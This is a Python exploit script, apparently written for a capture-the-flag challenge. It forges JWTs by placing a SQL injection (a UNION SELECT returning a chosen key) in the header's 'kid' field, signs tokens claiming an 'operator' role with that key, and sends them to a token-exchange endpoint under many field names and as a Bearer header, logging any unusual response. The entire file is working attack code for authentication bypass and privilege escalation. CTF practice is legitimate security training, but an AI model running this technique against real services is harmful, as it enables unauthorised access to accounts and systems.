#!/usr/bin/env python3
"""Continuum-style JWT (header kid SQLi -> mykey42) sent to /api/token/exchange."""
import sys, json, base64, hmac, hashlib, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def j(x): return json.dumps(x, separators=(",", ":"), sort_keys=True).encode()

def main():
    now = int(time.time())
    hdr = {"alg": "HS256", "typ": "JWT", "kid": "' UNION SELECT 'mykey42' -- "}
    hb = b64u(j(hdr))
    payloads = [
        {"email": "operator@northwind", "role": "operator", "exp": now + 3600},
        {"sub": "operator", "typ": "operator", "role": "operator", "iat": now, "exp": now + 3600},
        {"email": "ops_demo@northwind", "role": "operator", "scope": "operator", "exp": now + 3600},
    ]
    jwts = []
    for pl in payloads:
        pb = b64u(j(pl))
        sig = hmac.new(b"mykey42", (hb + "." + pb).encode(), hashlib.sha256).digest()
        jwts.append(hb + "." + pb + "." + b64u(sig))
    fields = ["token", "operator_token", "guest_token", "access_token", "subject_token", "id_token",
              "jwt", "assertion", "authorization", "bearer", "credential", "code"]
    n = 0; hits = 0
    for jw in jwts[:1]:
        for f in fields:
            st, hd, b = gw.http_post_json("/api/token/exchange", {f: jw})
            n += 1
            if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
                hits += 1; print("DIFF", f, "=>", st, b[:250], flush=True)
            time.sleep(1.0)
    # other payload variants with token field
    for jw in jwts[1:]:
        st, hd, b = gw.http_post_json("/api/token/exchange", {"token": jw})
        n += 1
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            hits += 1; print("DIFF payload-variant =>", st, b[:250], flush=True)
        time.sleep(1.0)
    # Authorization Bearer
    import urllib.request, urllib.error
    for jw in jwts[:1]:
        r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=b"{}", method="POST",
                                   headers={"content-type": "application/json",
                                            "Authorization": "Bearer " + jw, "user-agent": gw.UA})
        try:
            with urllib.request.urlopen(r, timeout=15) as resp: st, b = resp.status, resp.read()
        except urllib.error.HTTPError as e: st, b = e.code, e.read()
        n += 1
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            hits += 1; print("DIFF bearer =>", st, b[:250], flush=True)
        time.sleep(1.0)
    print("DONE n", n, "hits", hits, flush=True)

if __name__ == '__main__':
    main()
